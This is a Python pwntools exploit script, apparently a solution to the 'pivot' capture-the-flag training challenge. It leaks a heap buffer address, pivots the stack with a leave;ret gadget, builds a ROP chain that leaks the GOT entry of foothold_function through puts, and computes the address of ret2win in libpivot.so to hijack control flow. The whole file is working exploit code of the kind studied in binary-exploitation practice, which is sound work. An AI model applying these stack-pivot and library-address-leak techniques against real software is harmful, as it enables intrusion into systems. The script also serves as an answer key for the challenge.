from pwn import *


binary = './pivot'
elf = context.binary= ELF(binary)
context.log_level = 'debug'

LEAVE_RET = 0x00000000004008ef # leave ; ret
POP_RDI   = 0x0000000000400a33 # pop rdi ; ret
RET       = 0x00000000004006b6 # ret
lib_pivot = ELF('./libpivot.so')


def leak_pivot() :
     p.recvuntil(b"to pivot:")
     leaked_buff= int(p.recvline().strip(), 16)
     log.success(f'leaked heap adress :{hex(leaked_buff)}')
     return leaked_buff

def smash(leaked_buff) :
     payload2 = b'A'*32
     payload2+= p64(leaked_buff)
     payload2+= p64(LEAVE_RET)
     payload2+=p64(RET)
     return payload2


p= process()

leaked_buff = leak_pivot()
payload2 = smash(leaked_buff)

payload1= flat(
     0 , 
     elf.symbols['foothold_function'],
     POP_RDI,
     elf.got['foothold_function'],
     elf.plt['puts'],
     elf.symbols['main']
)

p.recvuntil(b">")
p.sendline(payload1)
# first chain 
p.recvuntil(b"smash\n>")
p.sendline(payload2)
p.recvuntil(b"into libpivot\n")
leaked_foothold = u64(p.recvline().rstrip(b'\n').ljust(8,b'\x00'))
log.success(f'leaked entry {hex(leaked_foothold)}')

ret2win_offset= lib_pivot.symbols['ret2win']
foothold_function_offset = lib_pivot.symbols['foothold_function']
ret2win = leaked_foothold - foothold_function_offset + ret2win_offset
log.success(f'fooot {hex(foothold_function_offset)}')
log.success(f'ret2win {hex(ret2win)}')

leaked_buff = leak_pivot()
payload2 = smash(leaked_buff)

payload3 =flat( 
     0,
     ret2win
)

p.recvuntil(b">")
p.sendline(payload3)

p.recvuntil(b"smash\n>")
p.sendline(payload2)


p.interactive()